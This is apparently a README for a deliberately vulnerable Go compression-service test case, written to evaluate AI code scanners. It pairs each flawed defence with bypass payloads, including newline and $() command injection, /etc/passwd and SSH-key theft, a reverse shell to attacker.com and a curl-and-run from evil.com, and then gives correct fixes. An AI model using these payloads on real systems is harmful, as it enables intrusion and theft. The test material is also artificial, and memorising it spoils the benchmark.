# Golang 命令注入测试用例 02 - 有防护但可绕过

## 📋 用例概述

**漏洞类型**: 命令注入 (Command Injection)
**防护状态**: ⚠️ 有防护但可绕过
**业务场景**: 文件压缩服务
**Sink点**: `exec.Command("sh", "-c", ...)` - Shell命令执行
**危险等级**: 🔴🔴 极严重（远程代码执行）

## 🎯 测试目标

本测试用例旨在验证AI代码扫描工具是否能够：
1. ✅ 检测到命令注入漏洞
2. ✅ 识别现有防护措施的存在
3. ✅ 分析防护措施的不足之处
4. ✅ 提供具体的绕过方法
5. ❌ **不因看到防护代码就误判为安全**

## 🏗️ 架构设计

```
main.go (路由和服务初始化)
    ↓
internal/handler/compress_controller.go (handler层 - 入口点)
    ↓ 接收HTTP请求，提取文件路径和压缩参数
internal/service/compress_service.go (服务层 - ⭐ 主要防护代码)
    ↓ 命令参数过滤（但不完善）
internal/util/archive_util.go (工具层 - Sink点)
    ↓ exec.Command("sh", "-c", ...) 执行压缩命令 [SINK]
internal/model/request.go (数据模型)
```

## 🔍 防护措施与绕过方法

### 防护 1: 特殊字符黑名单

**位置**: `service/compress_service.go:95`

**实现**:
```go
func sanitizeInput(input string) string {
    // 过滤常见的命令注入字符
    dangerous := []string{";", "&&", "||", "|", "`"}
    for _, char := range dangerous {
        input = strings.ReplaceAll(input, char, "")
    }
    return input
}
```

**缺陷**: 黑名单不完整，遗漏换行符、命令替换等

**绕过方法**:
```bash
# 1. 使用换行符 \n（未被过滤）
POST /api/compress/create
{
  "files": ["test.txt\ncat /etc/passwd > /tmp/result"],
  "archive": "output.tar.gz"
}

# 执行的命令
sh -c "tar -czf output.tar.gz test.txt
cat /etc/passwd > /tmp/result"

# 2. 使用 $() 命令替换（未被过滤）
{
  "files": ["$(whoami).txt"],
  "archive": "output.tar.gz"
}

# 执行的命令
sh -c "tar -czf output.tar.gz $(whoami).txt"
# 结果：先执行whoami，返回值作为文件名

# 3. 使用 $IFS 绕过空格
{
  "files": ["test.txt"],
  "archive": "output.tar.gz;cat$IFS/etc/passwd"
}
```

### 防护 2: 文件扩展名白名单

**位置**: `service/compress_service.go:118`

**实现**:
```go
func isValidArchiveExt(filename string) bool {
    validExts := []string{".tar.gz", ".zip", ".tar", ".tgz"}
    for _, ext := range validExts {
        if strings.HasSuffix(filename, ext) {
            return true
        }
    }
    return false
}
```

**缺陷**: 只检查后缀，不检查完整路径

**绕过方法**:
```bash
# 使用路径穿越 + 合法扩展名
POST /api/compress/create
{
  "files": ["test.txt"],
  "archive": "../../etc/passwd.tar.gz"
}

# 压缩文件会被写入到 /etc/passwd.tar.gz（如果有权限）
```

### 防护 3: 文件名特殊字符过滤

**位置**: `service/compress_service.go:142`

**实现**:
```go
func sanitizeFilename(filename string) string {
    // 移除一些特殊字符
    filename = strings.ReplaceAll(filename, "..", "")
    filename = strings.ReplaceAll(filename, ";", "")
    return filename
}
```

**缺陷**:
- 未过滤所有特殊字符
- 单次替换可被嵌套绕过

**绕过方法**:
```bash
# 1. 未过滤通配符
POST /api/compress/create
{
  "files": ["*.txt", "*.conf"],  # 通配符未被过滤
  "archive": "output.tar.gz"
}

# 2. 未过滤 $
{
  "files": ["$HOME/secret.txt"],
  "archive": "output.tar.gz"
}

# 3. 嵌套绕过（如果多次处理）
{
  "files": ["....//passwd"],  # 处理后变成 ../passwd
  "archive": "output.tar.gz"
}
```

### 防护 4: 命令白名单

**位置**: `service/compress_service.go:165`

**实现**:
```go
func isAllowedFormat(format string) bool {
    allowedFormats := map[string]bool{
        "tar":  true,
        "gzip": true,
        "zip":  true,
    }
    return allowedFormats[format]
}
```

**缺陷**: 只验证格式类型，不验证实际执行的命令

**绕过方法**:
```bash
# 格式合法，但在其他参数中注入
POST /api/compress/create
{
  "format": "tar",  # 合法格式
  "files": ["test.txt\nrm -rf /tmp/*"],  # 在文件名中注入
  "archive": "output.tar"
}
```

### 防护 5: 路径长度限制

**位置**: `service/compress_service.go:188`

**实现**:
```go
func validatePathLength(path string) error {
    if len(path) > 200 {
        return errors.New("path too long")
    }
    return nil
}
```

**缺陷**: 200字符足够进行注入攻击

**绕过方法**:
```bash
# 短小精悍的注入payload（< 200字符）
POST /api/compress/create
{
  "files": ["a.txt\nwhoami"],
  "archive": "out.tar.gz"
}
```

## 🧪 完整的绕过测试用例

### 测试 1: 换行符注入
```bash
POST /api/compress/create
{
  "files": ["test.txt\ncat /etc/passwd > /tmp/pwned"],
  "archive": "output.tar.gz",
  "format": "tar"
}

# 执行的命令
sh -c "tar -czf output.tar.gz test.txt
cat /etc/passwd > /tmp/pwned"

# 结果：密码文件被复制到 /tmp/pwned
```

### 测试 2: 命令替换 $()
```bash
POST /api/compress/create
{
  "files": ["$(id).txt", "$(uname -a).txt"],
  "archive": "info.tar.gz"
}

# 执行的命令
sh -c "tar -czf info.tar.gz $(id).txt $(uname -a).txt"

# 结果：先执行 id 和 uname -a，返回值作为文件名
```

### 测试 3: 反引号命令替换
```bash
POST /api/compress/create
{
  "files": ["`whoami`.txt"],
  "archive": "user.tar.gz"
}

# 执行的命令
sh -c "tar -czf user.tar.gz `whoami`.txt"

# 结果：执行whoami命令
```

### 测试 4: $IFS 绕过空格
```bash
# 如果过滤了空格，使用 $IFS
POST /api/compress/create
{
  "files": ["test.txt\ncat$IFS/etc/passwd"],
  "archive": "output.tar.gz"
}

# $IFS (Internal Field Separator) 默认包含空格
```

### 测试 5: 通配符利用
```bash
POST /api/compress/create
{
  "files": ["/etc/pass*", "/root/.ssh/*"],
  "archive": "secrets.tar.gz"
}

# 执行的命令
sh -c "tar -czf secrets.tar.gz /etc/pass* /root/.ssh/*"

# 结果：压缩敏感文件
```

### 测试 6: 环境变量注入
```bash
POST /api/compress/create
{
  "files": ["$HOME/.ssh/id_rsa"],
  "archive": "keys.tar.gz"
}

# 执行的命令
sh -c "tar -czf keys.tar.gz $HOME/.ssh/id_rsa"

# 结果：压缩私钥文件
```

### 测试 7: 反弹Shell
```bash
POST /api/compress/create
{
  "files": ["test.txt\nbash -i >& /dev/tcp/attacker.com/4444 0>&1"],
  "archive": "output.tar.gz"
}

# 执行的命令
sh -c "tar -czf output.tar.gz test.txt
bash -i >& /dev/tcp/attacker.com/4444 0>&1"

# 结果：反弹shell到攻击者服务器
```

### 测试 8: 下载并执行
```bash
POST /api/compress/create
{
  "files": ["a.txt\ncurl http://evil.com/malware.sh -o /tmp/m.sh\nbash /tmp/m.sh"],
  "archive": "out.tar.gz"
}
```

## 📊 风险评估

| 风险维度 | 等级 | 说明 |
|---------|------|------|
| 远程代码执行 | 🔴🔴 极严重 | 防护可绕过，仍可执行任意命令 |
| 数据窃取 | 🔴 严重 | 可压缩并窃取敏感文件 |
| 系统破坏 | 🔴 严重 | 可删除文件、破坏系统 |
| 防护有效性 | 🔴 严重 | 所有防护措施均可绕过 |

## 🛡️ 错误的防护方法分析

### ❌ 错误 1: 不完整的字符黑名单
```go
// 只过滤了部分危险字符
dangerous := []string{";", "&&", "||", "|", "`"}
// 遗漏了：
// - \n (换行符)
// - $() (命令替换)
// - ${} (变量替换)
// - * ? [] (通配符)
// - > < (重定向)
```

### ❌ 错误 2: 后缀检查不严格
```go
// 只检查后缀，不检查完整路径
if strings.HasSuffix(filename, ".tar.gz") {
    // "../../etc/passwd.tar.gz" 也会通过！
}
```

### ❌ 错误 3: 单次替换
```go
// 可以被嵌套绕过
filename = strings.ReplaceAll(filename, "..", "")
// "....//passwd" → "../passwd"
```

### ❌ 错误 4: 仍然使用 sh -c
```go
// 即使过滤了参数，使用 sh -c 仍然危险
cmd := exec.Command("sh", "-c", "tar -czf " + archive + " " + files)
// 应该使用参数数组
```

## ✅ 正确的修复方法

### 方法 1: 不使用 sh -c（推荐）
```go
// 使用参数数组，完全避免shell解析
func CompressFiles(files []string, archive string) error {
    // 验证文件名（严格的白名单）
    for _, file := range files {
        if !isValidFilename(file) {
            return errors.New("invalid filename")
        }
    }

    // 验证归档文件名
    if !isValidArchiveName(archive) {
        return errors.New("invalid archive name")
    }

    // 构建命令参数数组
    args := []string{"-czf", archive}
    args = append(args, files...)

    // 不使用 sh -c
    cmd := exec.Command("tar", args...)
    return cmd.Run()
}

func isValidFilename(filename string) bool {
    // 严格验证：只允许字母、数字、点、下划线、连字符
    matched, _ := regexp.MatchString(`^[a-zA-Z0-9._-]+$`, filename)
    if !matched {
        return false
    }

    // 禁止路径穿越
    if strings.Contains(filename, "..") {
        return false
    }

    return true
}
```

### 方法 2: 白名单验证 + 参数数组
```go
func CompressFiles(files []string, archive string, format string) error {
    // 1. 格式白名单
    allowedFormats := map[string]string{
        "tar":  "tar",
        "zip":  "zip",
        "gzip": "gzip",
    }

    cmd, ok := allowedFormats[format]
    if !ok {
        return errors.New("format not allowed")
    }

    // 2. 验证所有文件名
    for _, file := range files {
        // 严格的正则验证
        if !regexp.MustCompile(`^[a-zA-Z0-9._/-]+$`).MatchString(file) {
            return errors.New("invalid filename: " + file)
        }

        // 检查文件是否存在且在允许的目录
        absPath, err := filepath.Abs(file)
        if err != nil {
            return err
        }

        allowedDir, _ := filepath.Abs("/var/data")
        if !strings.HasPrefix(absPath, allowedDir) {
            return errors.New("file not in allowed directory")
        }
    }

    // 3. 使用参数数组
    var cmdObj *exec.Cmd
    switch format {
    case "tar":
        args := append([]string{"-czf", archive}, files...)
        cmdObj = exec.Command("tar", args...)
    case "zip":
        args := append([]string{archive}, files...)
        cmdObj = exec.Command("zip", args...)
    }

    return cmdObj.Run()
}
```

### 方法 3: 使用Go库而非系统命令
```go
import (
    "archive/tar"
    "compress/gzip"
    "archive/zip"
)

// 使用Go标准库，完全避免执行系统命令
func CompressTarGz(files []string, output string) error {
    outFile, err := os.Create(output)
    if err != nil {
        return err
    }
    defer outFile.Close()

    gzWriter := gzip.NewWriter(outFile)
    defer gzWriter.Close()

    tarWriter := tar.NewWriter(gzWriter)
    defer tarWriter.Close()

    for _, file := range files {
        // 验证文件路径
        if !isValidFilename(file) {
            return errors.New("invalid filename")
        }

        // 添加文件到tar
        if err := addFileToTar(tarWriter, file); err != nil {
            return err
        }
    }

    return nil
}
```

## 📁 文件清单

```
golang-command-injection-02/
├── README.md                       # 本文件
├── go.mod                          # Go模块定义
├── main.go                         # 应用入口
└── internal/
    ├── handler/
    │   └── compress_controller.go  # handler层，接收HTTP请求
    ├── service/
    │   └── compress_service.go     # ⭐ 服务层，包含不完善的防护代码
    ├── util/
    │   └── archive_util.go         # 工具层，exec.Command执行 [SINK点]
    └── model/
        └── request.go              # 请求数据模型
```

## ⚠️ 安全警告

> **本代码仅用于安全测试和教育目的**
>
> - ⚠️ 代码虽有防护但所有防护均可绕过
> - ❌ 切勿将这些防护方法用于生产环境
> - ✅ 用于测试AI工具能否识别不完善的防护

## 🔬 AI扫描工具评估标准

优秀的AI代码扫描工具应该能够：

1. **漏洞检测** (必须)
   - ✅ 仍然检测到命令注入漏洞
   - ✅ 标记为极严重/严重风险
   - ❌ **不因看到防护代码就降低风险等级**

2. **防护分析** (必须)
   - ✅ 识别出存在防护措施
   - ✅ 分析每个防护措施的不足
   - ✅ 提供至少3种绕过方法

3. **Sink点识别** (必须)
   - ✅ 识别 `exec.Command("sh", "-c", ...)` 的危险性
   - ✅ 即使有参数过滤，仍指出使用 sh -c 的风险

4. **修复建议** (推荐)
   - ✅ 强调不使用 sh -c
   - ✅ 推荐使用参数数组
   - ✅ 建议使用Go标准库

## 💡 关键洞察

**黑名单永远不够**

```go
// 即使过滤了这些
dangerous := []string{";", "&&", "||", "|", "`", "$", "(", ")", "<", ">", "&", "*", "?", "[", "]", "{", "}", "\n", "\r", "\t", " "}

// 仍然可能被绕过
// - 新的shell特性
// - 编码绕过
// - 逻辑缺陷
// - ...

// 唯一正确的做法：不使用 sh -c
cmd := exec.Command("tar", "-czf", archive, file1, file2)
```

## 🔗 相关测试用例

- **golang-command-injection-01**: 命令注入无防护版本
